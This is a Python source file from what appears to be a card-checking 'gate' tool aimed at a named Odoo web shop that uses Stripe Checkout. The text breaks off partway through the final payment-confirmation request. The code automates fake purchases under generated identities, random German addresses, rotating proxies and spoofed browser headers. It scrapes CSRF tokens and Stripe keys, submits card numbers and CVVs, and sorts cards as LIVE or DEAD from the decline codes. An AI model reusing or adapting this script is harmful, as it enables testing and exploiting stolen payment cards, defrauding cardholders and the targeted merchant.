"""
Gate Odoo + Stripe — CHK PIRATAS.
Sitio: gaytstore.eu (Odoo eCommerce + Stripe Checkout hosted)
Flujo:
  1. GET  /shop/cart                        → warm-up sesión + csrf_token
  2. POST /shop/cart/update                 → agregar producto
  3. GET  /shop/address                     → extraer csrf_token del formulario
  4. POST /shop/address                     → enviar billing (DE + datos aleatorios)
  5. GET  /shop/payment                     → acquirer_id + csrf; pk_live_ desde js.stripe.com/v3/
  6. cs_live_ leído desde env CS_LIVE_ODOO  → se pasa directo al paso 6b
  6b. GET checkout.stripe.com/c/pay/cs_live_... → extraer clientSecret / pi_ del HTML
  7. POST api.stripe.com/v1/payment_methods → crear PM con datos de tarjeta
  8. POST api.stripe.com/v1/payment_intents/{pi}/confirm  → resultado final

NOTA: CS_LIVE_ODOO se configura en el .env como CS_LIVE_ODOO=cs_live_xxxx
      pk_live_ se extrae del bundle js.stripe.com/v3/ si no está en el HTML.
"""
import asyncio
import json
import os
import re
import random
import uuid

import requests
from bs4 import BeautifulSoup

from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult
from app.utils.fakeid import generate_fake_identity

logger = get_logger("gates.odoo")

# ── Constantes del sitio ──────────────────────────────────────────────────────
SITE_BASE      = "https://www.gaytstore.eu"
CART_URL       = f"{SITE_BASE}/shop/cart"
CART_UPDATE    = f"{SITE_BASE}/shop/cart/update"
ADDRESS_URL    = f"{SITE_BASE}/shop/address"
CONFIRM_URL    = f"{SITE_BASE}/shop/confirm_order"
PAYMENT_URL    = f"{SITE_BASE}/shop/payment"
STRIPE_PM_URL       = "https://api.stripe.com/v1/payment_methods"
STRIPE_PI_URL       = "https://api.stripe.com/v1/payment_intents"
STRIPE_3DS_URL      = "https://api.stripe.com/v1/3ds2/authenticate"
STRIPE_CHECKOUT_URL = "https://checkout.stripe.com/c/pay/"

# Producto fijo del sitio
PRODUCT_ID = "125469"

SEC_CH_UA = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
]

# Datos de billing Alemania (el sitio es .eu y acepta DE)
DE_BILLING = [
    {"street": "Gotthardstrasse 66",    "zip": "99084", "city": "Erfurt",      "state_id": ""},
    {"street": "Hauptstraße 12",        "zip": "10115", "city": "Berlin",      "state_id": ""},
    {"street": "Königsallee 50",        "zip": "40212", "city": "Düsseldorf",  "state_id": ""},
    {"street": "Marienplatz 1",         "zip": "80331", "city": "München",     "state_id": ""},
    {"street": "Zeil 106",              "zip": "60313", "city": "Frankfurt",   "state_id": ""},
    {"street": "Mönckebergstraße 7",    "zip": "20095", "city": "Hamburg",     "state_id": ""},
    {"street": "Hohe Straße 41",        "zip": "50667", "city": "Köln",        "state_id": ""},
    {"street": "Schlossstraße 28",      "zip": "70173", "city": "Stuttgart",   "state_id": ""},
]

# country_id 57 = Alemania en Odoo
DE_COUNTRY_ID = "57"


# ── Helpers ───────────────────────────────────────────────────────────────────

def _gen_guid() -> str:
    return str(uuid.uuid4()).replace("-", "") + str(random.randint(100000, 999999))


def _gen_session_id() -> str:
    return str(uuid.uuid4())


def _nav_headers(ua: str, referer: str, fetch_site: str = "same-origin") -> dict:
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
        "priority": "u=0, i",
        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document", "sec-fetch-mode": "navigate",
        "sec-fetch-site": fetch_site, "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": ua, "referer": referer,
    }


def _extract_csrf(html: str) -> str | None:
    """
    Extrae el csrf_token del HTML de Odoo.
    Odoo lo expone en 3 lugares distintos:
      A) <script> var odoo = { csrf_token: "xxx" ... }
      B) <input type="hidden" name="csrf_token" value="xxx"/>
      C) <meta name="csrf-token" content="xxx"/>
    """
    # ── A) Objeto JS de Odoo (web.layout.odooscript) ─────────────────────────
    # Formato: var odoo = { csrf_token: "xxx", ... }
    # Captura tanto comillas dobles como simples, con o sin espacios
    js_patterns = [
        r'["\']csrf_token["\'\s]*:\s*["\']([a-f0-9]{40,}o\d+)["\']',  # formato típico Odoo: hex+o+timestamp
        r'csrf_token["\'\s]*:\s*["\']([^"\']{20,})["\']',              # cualquier valor largo
        r'var\s+odoo\s*=\s*\{[^}]*csrf_token\s*:\s*["\']([^"\']+)["\']',  # dentro del var odoo
    ]
    for p in js_patterns:
        m = re.search(p, html, re.IGNORECASE)
        if m:
            return m.group(1)

    # ── B) Input hidden ───────────────────────────────────────────────────────
    # Orden de atributos puede variar: name antes o después de value
    input_patterns = [
        r'name=["\']csrf_token["\'][^>]*value=["\']([^"\']+)["\']',
        r'value=["\']([^"\']+)["\'][^>]*name=["\']csrf_token["\']',
    ]
    for p in input_patterns:
        m = re.search(p, html, re.IGNORECASE)
        if m:
            return m.group(1)

    # ── C) Meta tag ───────────────────────────────────────────────────────────
    meta_patterns = [
        r'<meta[^>]*name=["\']csrf-token["\'][^>]*content=["\']([^"\']+)["\']',
        r'<meta[^>]*content=["\']([^"\']+)["\'][^>]*name=["\']csrf-token["\']',
    ]
    for p in meta_patterns:
        m = re.search(p, html, re.IGNORECASE)
        if m:
            return m.group(1)

    # ── D) Fallback genérico con BeautifulSoup ────────────────────────────────
    try:
        soup = BeautifulSoup(html, "html.parser")
        # Input hidden
        for inp in soup.find_all("input", {"name": "csrf_token"}):
            if inp.get("value"):
                return inp["value"]
        # Meta tag (nombre con guión)
        meta = soup.find("meta", attrs={"name": re.compile(r"csrf.?token", re.I)})
        if meta and meta.get("content"):
            return meta["content"]
        # Buscar en scripts inline: cualquier asignación de csrf_token
        for script in soup.find_all("script"):
            if script.string and "csrf_token" in script.string:
                m = re.search(r'csrf_token["\'\s]*[=:]\s*["\']([^"\']{20,})["\']', script.string)
                if m:
                    return m.group(1)
    except Exception:
        pass

    return None


def _extract_stripe_pk(html: str) -> str | None:
    """Extrae la publishableKey de Stripe del HTML de Odoo /shop/payment."""
    patterns = [
        r'"key"\s*:\s*"(pk_live_[^"]+)"',
        r"'key'\s*:\s*'(pk_live_[^']+)'",
        r'"publishableKey"\s*:\s*"(pk_live_[^"]+)"',
        r"publishableKey\s*[=:]\s*['\"]?(pk_live_[^'\"&\s]+)",
        r'data-publishable-key=["\']([^"\']+)["\']',
        r"(pk_live_[A-Za-z0-9]{20,})",
    ]
    for p in patterns:
        m = re.search(p, html)
        if m:
            return m.group(1)
    return None


# Cache de la pk para evitar descargar js.stripe.com en cada check
_STRIPE_PK_CACHE: str | None = None


def _fetch_stripe_pk_from_js(ua: str) -> str | None:
    """
    Descarga el bundle js.stripe.com/v3/ y extrae la pk_live_ hardcodeada.
    Odoo Stripe Checkout embebe la pk directamente en ese bundle JS en un Set:
      new Set(["pk_live_51..."]),
    Se cachea en memoria para no descargar el bundle en cada check.
    """
    global _STRIPE_PK_CACHE
    if _STRIPE_PK_CACHE:
        logger.debug(f"[Odoo] pk_live_ desde cache: {_STRIPE_PK_CACHE[:20]}...")
        return _STRIPE_PK_CACHE

    try:
        r = requests.get(
            "https://js.stripe.com/v3/",
            headers={
                "accept": "*/*",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "referer": f"{SITE_BASE}/",
                "sec-ch-ua": SEC_CH_UA,
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "script",
                "sec-fetch-mode": "no-cors",
                "sec-fetch-site": "cross-site",
                "sec-fetch-storage-access": "active",
                "user-agent": ua,
            },
            timeout=20,
        )
    except Exception as e:
        logger.warning(f"[Odoo] No se pudo descargar js.stripe.com/v3/: {e}")
        return None

    if r.status_code not in (200, 304):
        logger.warning(f"[Odoo] js.stripe.com/v3/ devolvió HTTP {r.status_code}")
        return None

    js_text = r.text
    # El bundle contiene: new Set(["pk_live_51..."]) o Xh = new Set(["pk_live_..."])
    pk_patterns = [
        r'new\s+Set\(\["(pk_live_[A-Za-z0-9]{20,})"\]',   # new Set(["pk_live_..."])
        r'"(pk_live_[A-Za-z0-9]{40,})"',                   # cualquier string pk_live largo
        r"'(pk_live_[A-Za-z0-9]{40,})'",
    ]
    for p in pk_patterns:
        m = re.search(p, js_text)
        if m:
            pk = m.group(1)
            logger.debug(f"[Odoo] pk_live_ extraída de js.stripe.com/v3/: {pk[:20]}...")
            _STRIPE_PK_CACHE = pk
            return pk

    logger.warning("[Odoo] pk_live_ no encontrada en js.stripe.com/v3/")
    return None


def _extract_acquirer_id(html: str) -> str | None:
    """Extrae el acquirer_id de Stripe del HTML de Odoo /shop/payment."""
    patterns = [
        r'data-acquirer-id=["\'](\d+)["\']',
        r'acquirer_id["\s]*[=:]\s*["\']?(\d+)',
        r'"acquirer_id"\s*:\s*(\d+)',
        r'name=["\']acquirer_id["\'][^>]*value=["\'](\d+)["\']',
    ]
    for p in patterns:
        m = re.search(p, html)
        if m:
            return m.group(1)
    return None


def _extract_order_id(html: str) -> str | None:
    """
    Extrae el sale_order_id de Odoo del HTML de /shop/payment.
    Odoo lo pone en múltiples sitios:
      - data-order-id="12345"
      - "order_id": 12345
      - /shop/payment/transaction/12345
      - input hidden name="order_id"
      - data-id="12345" en el form de pago
    """
    patterns = [
        r'data-order-id=["\'](\d+)["\']',
        r'"order_id"\s*:\s*["\']?(\d+)',
        r"'order_id'\s*:\s*['\"]?(\d+)",
        r'/shop/payment/transaction/(\d+)',
        r'name=["\']order_id["\'][^>]*value=["\'](\d+)["\']',
        r'value=["\'](\d+)["\'][^>]*name=["\']order_id["\']',
        # Odoo a veces lo expone en el objeto JS window o en data-
        r'data-sale-order-id=["\'](\d+)["\']',
        r'"sale_order_id"\s*:\s*(\d+)',
        r'data-id=["\'](\d+)["\'][^>]*data-acquirer',
        r'data-acquirer[^>]*data-id=["\'](\d+)["\']',
    ]
    for p in patterns:
        m = re.search(p, html)
        if m:
            return m.group(1)

    # BeautifulSoup fallback: buscar en forms de pago
    try:
        soup = BeautifulSoup(html, "html.parser")
        for inp in soup.find_all("input", {"name": re.compile(r"order_id", re.I)}):
            if inp.get("value") and inp["value"].isdigit():
                return inp["value"]
        # Buscar botón/div con data-order-id
        for tag in soup.find_all(attrs={"data-order-id": True}):
            val = tag.get("data-order-id", "")
            if val.isdigit():
                return val
    except Exception:
        pass
    return None


def _extract_access_token(html: str) -> str | None:
    """
    Extrae el access_token de la orden de Odoo.
    A veces necesario para el JSON-RPC de transaction/.
    """
    patterns = [
        r'data-access-token=["\']([^"\']{8,})["\']',
        r'"access_token"\s*:\s*"([^"]{8,})"',
        r"'access_token'\s*:\s*'([^']{8,})'",
        r'name=["\']access_token["\'][^>]*value=["\']([^"\']{8,})["\']',
    ]
    for p in patterns:
        m = re.search(p, html)
        if m:
            return m.group(1)
    return None


def _get_cs_live_from_env() -> str | None:
    """
    Lee el cs_live_ desde la variable de entorno CS_LIVE_ODOO.
    Se configura en el .env como:  CS_LIVE_ODOO=cs_live_xxxxxxxxxxxx
    """
    val = os.environ.get("CS_LIVE_ODOO", "").strip()
    if not val:
        return None
    # Aceptar tanto con prefijo "cs_live_/cs_test_" como valor desnudo
    m = re.search(r'(cs_(?:live|test)_[A-Za-z0-9#_\-]+)', val)
    return m.group(1) if m else val  # si no matchea, devolver el valor tal cual


def _fetch_client_secret(cs_token: str, ua: str) -> tuple[str | None, str | None]:
    """
    Hace GET a checkout.stripe.com/c/pay/{cs_token} y extrae:
      - client_secret  → pi_live_xxx__secret_xxx  o  seti_xxx__secret_xxx
      - payment_intent → pi_xxx  (el ID puro sin el secret)

    Stripe embebe estos datos en el HTML como JSON dentro de un <script> o
    en window.__stripeInitData / __stripe_checkout_data.

    Retorna (client_secret, payment_intent_id) o (None, None) si falla.
    """
    checkout_url = f"{STRIPE_CHECKOUT_URL}{cs_token}"
    try:
        r = requests.get(
            checkout_url,
            headers={
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "sec-ch-ua": SEC_CH_UA,
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "document",
                "sec-fetch-mode": "navigate",
                "sec-fetch-site": "none",
                "upgrade-insecure-requests": "1",
                "user-agent": ua,
            },
            allow_redirects=True,
            timeout=25,
        )
    except Exception as e:
        logger.warning(f"[Odoo] Paso 6b: GET checkout falló: {e}")
        return None, None

    if r.status_code != 200:
        logger.warning(f"[Odoo] Paso 6b: HTTP {r.status_code} en checkout.stripe.com")
        return None, None

    html = r.text

    # ── Patrón 1: clientSecret en JSON embebido ──────────────────────────────
    # Stripe pone algo como: "clientSecret":"pi_live_xxx__secret_yyy"
    cs_patterns = [
        r'"clientSecret"\s*:\s*"((?:pi|seti)_(?:live|test)_[A-Za-z0-9]+__secret_[A-Za-z0-9]+)"',
        r'"client_secret"\s*:\s*"((?:pi|seti)_(?:live|test)_[A-Za-z0-9]+__secret_[A-Za-z0-9]+)"',
        r'clientSecret["\s]*[=:]\s*["\']?((?:pi|seti)_(?:live|test)_[A-Za-z0-9]+__secret_[A-Za-z0-9]+)',
        # A veces viene como "secret":"pi_live_xxx__secret_yyy"
        r'"secret"\s*:\s*"((?:pi|seti)_(?:live|test)_[A-Za-z0-9]+__secret_[A-Za-z0-9]+)"',
        # Formato compacto sin separador de "__secret_"
        r'((?:pi|seti)_(?:live|test)_[A-Za-z0-9]{20,}__secret_[A-Za-z0-9]+)',
    ]
    client_secret = None
    for p in cs_patterns:
        m = re.search(p, html)
        if m:
            client_secret = m.group(1)
            break

    # ── Patrón 2: payment_intent ID ─────────────────────────────────────────
    # Lo necesitamos para el endpoint /v1/payment_intents/{pi}/confirm
    pi_id = None
    if client_secret:
        # Extraerlo del propio client_secret: "pi_live_xxx__secret_yyy" → "pi_live_xxx"
        pi_m = re.match(r'((?:pi|seti)_(?:live|test)_[A-Za-z0-9]+)__secret_', client_secret)
        if pi_m:
            pi_id = pi_m.group(1)
    if not pi_id:
        # Buscar por separado en el HTML
        pi_m = re.search(r'"(pi_(?:live|test)_[A-Za-z0-9]{20,})"', html)
        if pi_m:
            pi_id = pi_m.group(1)

    if client_secret:
        logger.debug(f"[Odoo] Paso 6b OK | client_secret={client_secret[:25]}... | pi={pi_id}")
    else:
        # Loggear un fragmento para diagnóstico
        snippet = html[max(0, html.find("secret")-20):html.find("secret")+80] if "secret" in html else html[:200]
        logger.warning(f"[Odoo] Paso 6b: client_secret no encontrado. Fragmento: {repr(snippet[:200])}")

    return client_secret, pi_id


def _parse_stripe_result(resp_json: dict) -> tuple[str, str]:
    """
    Parsea respuestas de:
      - api.stripe.com/v1/payment_intents/{pi}/confirm
      - api.stripe.com/v1/3ds2/authenticate
      - api.stripe.com/v1/payment_methods
    Devuelve (status, message).
    """
    LIVE_CODES = {
        "insufficient_funds", "incorrect_cvc", "card_velocity_exceeded",
        "transaction_not_allowed", "card_not_supported",
        "currency_not_supported", "withdrawal_count_limit_exceeded",
        "card_declined",
    }

    if "error" in resp_json:
        err        = resp_json["error"]
        error_code = err.get("code", "unknown")
        error_msg  = err.get("message", "Stripe error")
        decline_code = err.get("decline_code", "")
        if error_code in LIVE_CODES or decline_code in LIVE_CODES:
            return "LIVE", f"{error_code}|{decline_code}: {error_msg}" if decline_code else f"{error_code}: {error_msg}"
        return "DEAD", f"{error_code}: {error_msg}"

    # ── Respuesta de payment_intents/confirm ─────────────────────────────────
    pi_status = resp_json.get("status", "")
    if pi_status == "succeeded":
        return "LIVE", "Charged — payment_intent succeeded."
    if pi_status == "requires_action":
        next_action = resp_json.get("next_action", {})
        action_type = next_action.get("type", "")
        return "3DS", f"requires_action: {action_type or 'unknown'}"
    if pi_status == "processing":
        return "LIVE", "Payment processing — card charged."
    if pi_status in ("requires_payment_method", "canceled"):
        return "DEAD", f"payment_intent status: {pi_status}"

    # ── Respuesta de 3ds2/authenticate ──────────────────────────────────────
    state = resp_json.get("state", "")
    if state == "succeeded":
        return "LIVE", "Charged — 3DS authenticated successfully."
    if state in ("requires_action", "processing"):
        return "3DS", f"3DS requires action: {state}"

    # ── Respuesta de payment_methods (pm_xxx creado) ─────────────────────────
    if resp_json.get("id", "").startswith("pm_"):
        return "LIVE", "Payment method created — card validated."

    # fallback
    return "DEAD", f"Unexpected response: {str(resp_json)[:150]}"


# ── Check principal ───────────────────────────────────────────────────────────

def _sync_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    gate_name = "Odoo Stripe"
    from app.services.proxy_manager import proxy_manager
    session   = requests.Session()
    _proxy    = proxy_manager.get_proxy() if proxy_manager.is_loaded else None
    if _proxy:
        session.proxies.update(_proxy.as_dict)
    ua        = random.choice(USER_AGENTS)
    identity  = generate_fake_identity()
    billing   = random.choice(DE_BILLING)

    first    = identity["first_name"]
    last     = identity["last_name"]
    name     = f"{first} {last}".upper()
    email    = f"{first.lower()}.{last.lower()}{random.randint(10, 999)}@gmail.com"
    phone    = f"+49{random.randint(1500000000, 1799999999)}"
    year_str = year[-2:] if len(year) == 4 else year

    try:
        # ── PASO 1: GET /shop/cart → warm-up sesión ───────────────────────────
        logger.debug("[Odoo] Paso 1: GET /shop/cart")
        try:
            r1 = session.get(
                CART_URL,
                headers=_nav_headers(ua, SITE_BASE + "/shop"),
                timeout=20,
            )
        except Exception as e:
            return CheckResult(
                status="ERROR", message=f"Paso 1 (GET cart) falló: {str(e)[:100]}",
                gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
            )
        if r1.status_code not in (200, 302):
            return CheckResult(
                status="ERROR", message=f"Paso 1: HTTP {r1.status_code} — posible bloqueo",
                gate_name=gate_name, response_raw=r1.text[:200], cc_bin=cc[:6],
            )

        # Extraer csrf_token del cart
        csrf1 = _extract_csrf(r1.text)
        if csrf1:
            logger.debug(f"[Odoo] Paso 1 OK | csrf={csrf1[:12]}... | cookies={list(session.cookies.keys())}")
        else:
            # Debug: mostrar fragmento del HTML para diagnóstico
            snippet = ""
            if "csrf_token" in r1.text:
                idx = r1.text.find("csrf_token")
                snippet = r1.text[max(0, idx-30):idx+80].replace("\n", " ")
            logger.warning(f"[Odoo] Paso 1: csrf no hallado. Fragmento: {repr(snippet[:150])}")
            logger.debug(f"[Odoo] Paso 1: cookies={list(session.cookies.keys())} HTTP={r1.status_code}")

        # ── PASO 2: POST /shop/cart/update → agregar producto ─────────────────
        logger.debug("[Odoo] Paso 2: POST /shop/cart/update")
        if not csrf1:
            return CheckResult(
                status="ERROR", message="Paso 2: csrf_token no encontrado en /shop/cart",
                gate_name=gate_name, response_raw=r1.text[:400], cc_bin=cc[:6],
            )
        try:
            r2 = session.post(
                CART_UPDATE,
                headers={
                    **_nav_headers(ua, SITE_BASE + "/shop"),
                    "cache-control": "max-age=0",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": SITE_BASE,
                },
                data={
                    "csrf_token":                    csrf1,
                    "product_id":                    PRODUCT_ID,
                    "quantity":                      "1",
                    "product_custom_attribute_values": "[]",
                    "variant_values":                "",
                    "no_variant_attribute_values":   "[]",
                    "add_qty":                       "1",
                },
                allow_redirects=True,
                timeout=20,
            )
        except Exception as e:
            return CheckResult(
                status="ERROR", message=f"Paso 2 (add product) falló: {str(e)[:100]}",
                gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
            )
        if r2.status_code not in (200, 302):
            return CheckResult(
                status="ERROR", message=f"Paso 2: HTTP {r2.status_code} al agregar producto",
                gate_name=gate_name, response_raw=r2.text[:200], cc_bin=cc[:6],
            )
        logger.debug(f"[Odoo] Paso 2 OK — producto agregado")

        # ── PASO 3: GET /shop/address → extraer csrf_token del formulario ─────
        logger.debug("[Odoo] Paso 3: GET /shop/address")
        try:
            r3 = session.get(
                ADDRESS_URL,
                headers=_nav_headers(ua, CART_URL),
                timeout=20,
            )
        except Exception as e:
            return CheckResult(
                status="ERROR", message=f"Paso 3 (GET address) falló: {str(e)[:100]}",
                gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
            )
        if r3.status_code != 200:
            return CheckResult(
                status="ERROR", message=f"Paso 3: HTTP {r3.status_code} en /shop/address",
                gate_name=gate_name, response_raw=r3.text[:300], cc_bin=cc[:6],
            )

        csrf3 = _extract_csrf(r3.text)
        if not csrf3:
            return CheckResult(
                status="ERROR", message="Paso 3: csrf_token no encontrado en /shop/address",
                gate_name=gate_name, response_raw=r3.text[:500], cc_bin=cc[:6],
            )
        logger.debug(f"[Odoo] Paso 3 OK | csrf={csrf3[:12]}...")

        # ── PASO 4: POST /shop/address → enviar billing ───────────────────────
        logger.debug("[Odoo] Paso 4: POST /shop/address")
        try:
            r4 = session.post(
                ADDRESS_URL,
                headers={
                    **_nav_headers(ua, ADDRESS_URL),
                    "cache-control": "max-age=0",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": SITE_BASE,
                },
                data={
                    "name":           name,
                    "email":          email,
                    "phone":          phone,
                    "company_name":   "",
                    "vat":            "",
                    "street":         billing["street"],
                    "street2":        "",
                    "zip":            billing["zip"],
                    "city":           billing["city"],
                    "country_id":     DE_COUNTRY_ID,
                    "state_id":       billing["state_id"],
                    "use_same":       "1",
                    "csrf_token":     csrf3,
                    "submitted":      "1",
                    "partner_id":     "-1",
                    "callback":       "",
                    "field_required": "name",
                },
                allow_redirects=True,
                timeout=20,
            )
        except Exception as e:
            return CheckResult(
                status="ERROR", message=f"Paso 4 (POST address) falló: {str(e)[:100]}",
                gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
            )
        if r4.status_code not in (200, 302):
            return CheckResult(
                status="ERROR", message=f"Paso 4: HTTP {r4.status_code} al enviar dirección",
                gate_name=gate_name, response_raw=r4.text[:300], cc_bin=cc[:6],
            )
        logger.debug(f"[Odoo] Paso 4 OK — billing enviado")

        # ── PASO 5: GET /shop/payment → pk_live_ + acquirer_id ───────────────
        # Primero confirm_order (puede ser necesario en algunos Odoo)
        logger.debug("[Odoo] Paso 5a: GET /shop/confirm_order")
        try:
            session.get(
                CONFIRM_URL,
                headers=_nav_headers(ua, ADDRESS_URL),
                timeout=20,
            )
        except Exception as e:
            logger.warning(f"[Odoo] Paso 5a warn (no crítico): {e}")

        logger.debug("[Odoo] Paso 5b: GET /shop/payment")
        try:
            r5 = session.get(
                PAYMENT_URL,
                headers=_nav_headers(ua, ADDRESS_URL),
                timeout=25,
            )
        except Exception as e:
            return CheckResult(
                status="ERROR", message=f"Paso 5 (GET payment) falló: {str(e)[:100]}",
                gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
            )
        if r5.status_code != 200:
            return CheckResult(
                status="ERROR", message=f"Paso 5: HTTP {r5.status_code} en /shop/payment",
                gate_name=gate_name, response_raw=r5.text[:300], cc_bin=cc[:6],
            )

        stripe_pk    = _extract_stripe_pk(r5.text)
        acquirer_id  = _extract_acquirer_id(r5.text)
        csrf5        = _extract_csrf(r5.text)
        order_id     = _extract_order_id(r5.text)
        access_token = _extract_access_token(r5.text)

        # ── Fallback pk_live_: extraer del bundle js.stripe.com/v3/ ──────────
        if not stripe_pk:
            logger.debug("[Odoo] Paso 5: pk no encontrada en HTML, intentando js.stripe.com/v3/")
            stripe_pk = _fetch_stripe_pk_from_js(ua)

        if not stripe_pk:
            return CheckResult(
                status="ERROR",
                message="Paso 5: pk_live_ no encontrada ni en /shop/payment ni en js.stripe.com/v3/",
                gate_name=gate_name, response_raw=r5.text[:500], cc_bin=cc[:6],
            )
        if not acquirer_id:
            acquirer_id = "9"
            logger.warning(f"[Odoo] acquirer_id no encontrado, usando fallback: {acquirer_id}")
        if not csrf5:
            return CheckResult(
                status="ERROR", message="Paso 5: csrf_token no encontrado en /shop/payment",
                gate_name=gate_name, response_raw=r5.text[:400], cc_bin=cc[:6],
            )

        logger.debug(
            f"[Odoo] Paso 5 OK | pk={stripe_pk[:20]}... | acquirer_id={acquirer_id} "
            f"| order_id={order_id} | access_token={access_token[:8] + '...' if access_token else 'None'} "
            f"| csrf={csrf5[:12]}..."
        )

        # Extraer muid/sid de cookies Stripe (si ya están presentes)
        muid = session.cookies.get("__stripe_mid", _gen_guid())
        sid  = session.cookies.get("__stripe_sid", _gen_guid())
        guid = _gen_guid()

        # ── PASO 6: Leer cs_live_ desde variable de entorno CS_LIVE_ODOO ──────
        logger.debug("[Odoo] Paso 6: leyendo CS_LIVE_ODOO desde entorno")
        cs_token = _get_cs_live_from_env()
        if not cs_token:
            return CheckResult(
                status="ERROR",
                message="Paso 6: CS_LIVE_ODOO no configurado en .env — agrega CS_LIVE_ODOO=cs_live_xxxx",
                gate_name=gate_name,
                response_raw="Variable de entorno CS_LIVE_ODOO vacía o ausente",
                cc_bin=cc[:6],
            )
        logger.debug(f"[Odoo] Paso 6 OK | cs_token={cs_token[:25]}...")

        # ── PASO 6b: GET checkout.stripe.com/c/pay/{cs_token} → client_secret ─
        # Odoo Hosted Checkout: el cs_live_ está en la URL pero el client_secret
        # (pi_live_xxx__secret_xxx) está dentro del HTML de la página de checkout.
        # Ese client_secret es el que necesitamos para confirmar el pago.
        logger.debug("[Odoo] Paso 6b: GET checkout.stripe.com para extraer client_secret")
        client_secret, pi_id = _fetch_client_secret(cs_token, ua)

        if not client_secret:
            return CheckResult(
                status="ERROR",
                message="Paso 6b: client_secret no encontrado en checkout.stripe.com",
                gate_name=gate_name,
                response_raw=f"cs_token={cs_token}",
                cc_bin=cc[:6],
            )

        # ── PASO 7: POST api.stripe.com/v1/payment_methods → crear PM ────────
        logger.debug("[Odoo] Paso 7: POST Stripe payment_methods")
        try:
            r7 = requests.post(
                STRIPE_PM_URL,
                headers={
                    "accept": "application/json",
                    "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": "https://js.stripe.com",
                    "referer": "https://js.stripe.com/",
                    "priority": "u=1, i",
                    "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
                    "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-site",
                    "user-agent": ua,
                },
                data={
                    "type":                     "card",
                    "card[number]":             cc,
                    "card[cvc]":                cvv,
                    "card[exp_month]":          month,
                    "card[exp_year]":           year_str,
                    "billing_details[name]":    name,
                    "billing_details[email]":   email,
                    "billing_details[address][country]": "DE",
                    "muid":                     muid,
                    "sid":                      sid,
                    "guid":                     guid,
                    "key":                      stripe_pk,
                    "payment_user_agent":       "stripe.js/d68d8e2c5f; stripe-js-v3/d68d8e2c5f; checkout",
                    "client_attribution_metadata[client_session_id]":            _gen_session_id(),
                    "client_attribution_metadata[checkout_session_id]":          cs_token,
                    "client_attribution_metadata[merchant_integration_source]":  "checkout",
                    "client_attribution_metadata[merchant_integration_version]": "hosted_checkout",
                    "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
                    "_stripe_version":          "2024-06-20",
                },
                timeout=25,
            )
        except Exception as e:
            return CheckResult(
                status="ERROR", message=f"Paso 7 (Stripe PM) falló: {str(e)[:100]}",
                gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6],
            )

        try:
            pm_json = r7.json()
        except (json.JSONDecodeError, ValueError):
            return CheckResult(
                status="ERROR", message="Paso 7: respuesta Stripe no es JSON",
                gate_name=gate_name, response_raw=r7.text[:300], cc_bin=cc[:6],
            )

        logger.debug(f"[Odoo] Paso 7 HTTP {r7.status_code} | {json.dumps(pm_json)[:200]}")

        # Si Stripe rechazó la tarjeta aquí mismo → resultado directo
        if "error" in pm_json:
            status, message = _parse_stripe_result(pm_json)
            return CheckResult(
                status=status, message=message,
                gate_name=gate_name,
                response_raw=json.dumps(pm_json),
                cc_bin=cc[:6],
            )

        pm_id = pm_json.get("id", "")
        if not pm_id.startswith("pm_"):
            return CheckResult(
                status="ERROR", message="Paso 7: Stripe no devolvió pm_id válido",
                gate_name=gate_name, response_raw=json.dumps(pm_json)[:300], cc_bin=cc[:6],
            )
        logger.debug(f"[Odoo] Paso 7 OK | pm_id={pm_id}")

        # ── PASO 8: POST /v1/payment_intents/{pi}/confirm → resultado final ───
        # Usamos el client_secret del paso 6b para confirmar el PaymentIntent.
        # Este es el flujo real de Stripe Hosted Checkout, no 3ds2/authenticate.
        checkout_referer = f"https://checkout.stripe.com/c/pay/{cs_token}"

        if pi_id:
            logger.debug(f"[Odoo] Paso 8: POST payment_intents/{pi_id[:20]}/confirm")
            try:
                r8 = requests.post(
                    f"{STRIPE_PI_URL}/{pi_id}/confirm",
                    headers={
                        "accept": "application/json",
                        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                        "content-type": "application/x-www-form-urlencoded",
                        "origin": "https://checkout.stripe.com",
                        "referer": checkout_referer,
                        "priority": "u=1, i",
                        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
